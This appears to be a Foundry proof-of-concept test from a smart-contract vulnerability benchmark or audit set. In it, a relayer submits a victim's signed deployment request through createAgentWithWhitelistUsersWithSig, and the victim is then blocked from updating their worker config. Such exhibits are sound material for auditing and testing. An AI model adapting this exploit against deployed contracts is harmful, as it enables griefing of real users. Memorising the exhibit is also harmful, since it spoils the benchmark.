// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";
import "../MockERC20.sol";

contract Exploit_293_L07_r1 is ExhibitHarness {
    MockERC721 nft;
    address victim;
    address relayer = address(0xCAFE);
    address userA = address(0xA11CE2);
    uint256 constant TOKEN_ID = 1;
    bytes32 constant PROJ_A = bytes32(uint256(1));
    bytes32 constant PROJ_V = bytes32(uint256(2));
    string constant PROPOSAL = "proposal";
    string constant SERVER = "server";
    string constant CONFIG = "config";

    function _setup() private {
        uint256 pk = 0xB0B;
        victim = vm.addr(pk);
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(victim, TOKEN_ID);
        blueprint.addWhitelistAddress(victim);
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
    }

    function _beforeProbe() private returns (bool) {
        vm.prank(userA);
        bytes32 reqA = blueprint.createAgentWithToken(PROJ_A, PROPOSAL, workerAddress, SERVER, address(mockToken));
        vm.prank(userA);
        return _probe(
            "updateConfig",
            address(blueprint),
            abi.encodeWithSelector(
                blueprint.updateWorkerDeploymentConfig.selector,
                address(mockToken),
                PROJ_A,
                reqA,
                CONFIG
            )
        );
    }

    function _attack() private {
        uint256 pk = 0xB0B;
        bytes32 digest = blueprint.getRequestDeploymentDigest(PROJ_V, PROPOSAL, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);
        vm.prank(relayer);
        blueprint.createAgentWithWhitelistUsersWithSig(
            PROJ_V, PROPOSAL, workerAddress, SERVER, TOKEN_ID, sig
        );
    }

    function _afterProbe() private returns (bool) {
        bytes32 reqV = blueprint.getLatestDeploymentRequestID(victim);
        vm.prank(victim);
        return _probe(
            "updateConfig",
            address(blueprint),
            abi.encodeWithSelector(
                blueprint.updateWorkerDeploymentConfig.selector,
                address(mockToken),
                PROJ_V,
                reqV,
                CONFIG
            )
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _setup();
        _attacker(relayer);
        _victim(victim);

        bool okBefore = _beforeProbe();
        assertTrue(okBefore, "before probe failed");

        _attack();

        bool okAfter = _afterProbe();
        assertFalse(okAfter, "after probe succeeded");
    }
}
